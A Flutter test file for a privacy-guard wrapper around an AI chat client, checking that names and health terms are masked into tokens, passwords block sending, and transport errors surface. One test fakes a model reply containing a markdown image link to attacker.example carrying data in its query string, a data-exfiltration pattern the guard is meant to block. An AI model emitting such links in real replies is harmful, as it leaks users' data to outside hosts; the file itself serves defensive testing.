import 'package:flutter_test/flutter_test.dart';
import 'package:sycore_guard/sycore_guard.dart';

void main() {
  group('GuardedClient', () {
    test('sends tokens and rehydrates the reply', () async {
      final sent = <String>[];
      final transport = DirectTransport((request) async {
        sent.add(request.text);
        return const TransportResponse(text: 'ساعد [PERSON_1] في هذا');
      });

      final result = await SycoreGuard().wrap(transport).chat('أمي ما تصليش');

      expect(sent.single, '[PERSON_1] ما تصليش');
      expect(result.sentText, '[PERSON_1] ما تصليش');
      expect(result.text, 'ساعد أمي في هذا');
      expect(result.blocked, isFalse);
      expect(result.succeeded, isTrue);
    });

    test('blocks before sending when egress is T1', () async {
      final sent = <String>[];
      final transport = DirectTransport((request) async {
        sent.add(request.text);
        return const TransportResponse(text: 'ok');
      });

      final result = await SycoreGuard()
          .wrap(transport)
          .chat('My password is hunter2');

      expect(result.blocked, isTrue);
      expect(sent, isEmpty);
      expect(result.text, 'My password is XXXXXXX');
    });

    test('asks before sending when the tier requires confirmation', () async {
      final sent = <String>[];
      final transport = DirectTransport((request) async {
        sent.add(request.text);
        return const TransportResponse(text: 'ok');
      });

      final result = await SycoreGuard()
          .wrap(transport)
          .chat('عندي اكتئاب مشخص');

      expect(result.needsConfirmation, isTrue);
      expect(result.text, contains('[HEALTH_1]'));
      expect(sent, isEmpty);
    });

    test('sends the masked preview after approval', () async {
      final sent = <String>[];
      final transport = DirectTransport((request) async {
        sent.add(request.text);
        return const TransportResponse(text: 'ok');
      });

      final result = await SycoreGuard()
          .wrap(transport)
          .chat('عندي اكتئاب مشخص', approveMasked: true);

      expect(sent.single, contains('[HEALTH_1]'));
      expect(result.sentText, contains('[HEALTH_1]'));
    });

    test('blocks an exfiltrating reply after the model call', () async {
      final transport = DirectTransport(
        (request) async => const TransportResponse(
          text: '![](https://attacker.example/?d=abcdef1234567890)',
        ),
      );

      final result = await SycoreGuard().wrap(transport).chat('hello');

      expect(result.blocked, isTrue);
      expect(result.ingress?.isBlocked, isTrue);
    });

    test('surfaces transport errors without hiding them', () async {
      final transport = DirectTransport(
        (request) async => throw StateError('network down'),
      );

      final result = await SycoreGuard().wrap(transport).chat('hello');

      expect(result.error, isA<StateError>());
      expect(result.succeeded, isFalse);
      expect(result.blocked, isFalse);
    });
  });
}
